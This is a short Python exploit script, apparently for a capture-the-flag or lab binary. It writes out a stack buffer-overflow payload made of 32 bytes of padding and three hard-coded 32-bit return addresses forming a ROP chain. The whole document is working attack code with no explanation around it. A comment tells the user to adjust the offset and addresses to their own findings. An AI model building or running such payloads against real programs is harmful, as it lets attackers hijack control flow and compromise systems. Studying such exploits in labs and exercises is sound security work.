#!/usr/bin/env python3
from struct import pack
import sys

# Adjust based on your findings:
offset = 32                 
rop1  = 0x8049162       
rop2  = 0x804918d        
rop3  = 0x80491b8       


payload  = b"A" * offset

payload += pack("<I", rop1)
payload += pack("<I", rop2)
payload += pack("<I", rop3)


sys.stdout.buffer.write(payload)

